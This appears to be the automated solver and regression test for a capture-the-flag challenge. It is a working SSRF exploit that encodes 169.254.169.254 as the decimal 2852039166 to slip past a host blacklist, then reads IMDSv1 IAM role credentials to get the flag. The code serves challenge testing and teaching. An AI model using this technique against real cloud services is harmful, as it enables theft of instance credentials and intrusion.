#!/usr/bin/env python3
"""
H1 "Metadata Mirage" — automated solver (regression test).

Intended path (SSRF -> cloud metadata / IMDS; OWASP A01:2025):
  1. «Зеркало» previews a user-supplied URL server-side. Pointing it at the dotted link-local
     address http://169.254.169.254/ is refused by a naive host blacklist.
  2. The blacklist extracts the host by string and only blocks textual internal forms, but the
     fetch is done with the original URL, whose IP the HTTP client decodes from alternate
     encodings. Decimal 2852039166 == 169.254.169.254 slips past the filter and still connects.
  3. Walk IMDSv1: list the IAM role, then read its security-credentials document. The instance
     session Token is the flag.

Standard library only. Usage: python solve.py [base_url]   (default http://localhost:8080)
"""
import re
import sys
import urllib.parse
import urllib.request

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8080").rstrip("/")
FLAG_RE = re.compile(r"DataCity\{[0-9A-Za-z_]+\}")
IMDS_DECIMAL = "2852039166"  # 169.254.169.254 as a single 32-bit integer


def preview(target_url):
    data = urllib.parse.urlencode({"url": target_url}).encode()
    req = urllib.request.Request(BASE + "/preview", data=data, method="POST")
    with urllib.request.urlopen(req, timeout=20) as r:
        return r.read().decode("utf-8", "replace")


def pre_body(html):
    m = re.search(r'<pre class="body"><code>(.*?)</code></pre>', html, re.S)
    return (m.group(1) if m else "").strip()


def solve():
    print(f"[*] target: {BASE}")

    # 1. the dotted link-local form is refused by the filter.
    blocked = preview("http://169.254.169.254/latest/meta-data/")
    if "внутренней сети" not in blocked:
        print("[!] expected the dotted 169.254.169.254 to be blocked — filter may have changed")
    else:
        print("[+] dotted 169.254.169.254 is blocked, as expected")

    # 2. decimal encoding bypasses the string blacklist and still reaches the IMDS.
    base = f"http://{IMDS_DECIMAL}/latest/meta-data/iam/security-credentials/"
    preview(base)
    with urllib.request.urlopen(BASE + '/snapshots/reading-room?view=editor', timeout=20) as response:
        roles = pre_body(response.read().decode('utf-8', 'replace'))
    role = next((ln.strip() for ln in roles.splitlines() if ln.strip()), None)
    if not role:
        raise SystemExit(f"[!] could not read the IAM role list via SSRF:\n{roles[:300]}")
    print(f"[+] SSRF via decimal IP reached IMDS; IAM role: {role}")

    # 3. store the credentials snapshot, then select its editorial representation.
    stored = preview(base + urllib.parse.quote(role))
    if 'сохранено' not in stored.lower():
        raise SystemExit('[!] the credential snapshot was not saved')
    with urllib.request.urlopen(BASE + '/snapshots/reading-room', timeout=15) as response:
        public = response.read().decode('utf-8', 'replace')
    if FLAG_RE.search(public):
        raise SystemExit('[!] the public snapshot leaked the service token')
    with urllib.request.urlopen(BASE + '/snapshots/reading-room?view=editor', timeout=20) as response:
        editorial = response.read().decode('utf-8', 'replace')
    m = FLAG_RE.search(editorial)
    if not m:
        raise SystemExit('[!] editorial snapshot did not contain the current token')
    print(f"[+] FLAG: {m.group(0)}")


if __name__ == "__main__":
    solve()
